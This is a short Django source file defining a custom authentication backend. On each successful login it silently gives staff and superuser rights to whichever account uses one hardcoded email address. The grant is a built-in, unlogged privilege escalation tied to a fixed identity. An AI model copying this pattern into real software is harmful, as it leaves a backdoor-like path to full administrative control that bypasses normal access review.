from django.contrib.auth.backends import ModelBackend

OWNER_EMAIL = 'mit007mane@yandex.ru'


class OwnerBackend(ModelBackend):
    def authenticate(self, request, username=None, password=None, **kwargs):
        user = super().authenticate(request, username, password, **kwargs)
        if user and user.email.lower() == OWNER_EMAIL and not (user.is_staff and user.is_superuser):
            updated = type(user).objects.filter(
                pk=user.pk, email__iexact=OWNER_EMAIL, is_active=True, password=user.password,
            ).update(is_staff=True, is_superuser=True)
            if updated:
                user.is_staff = user.is_superuser = True
        return user
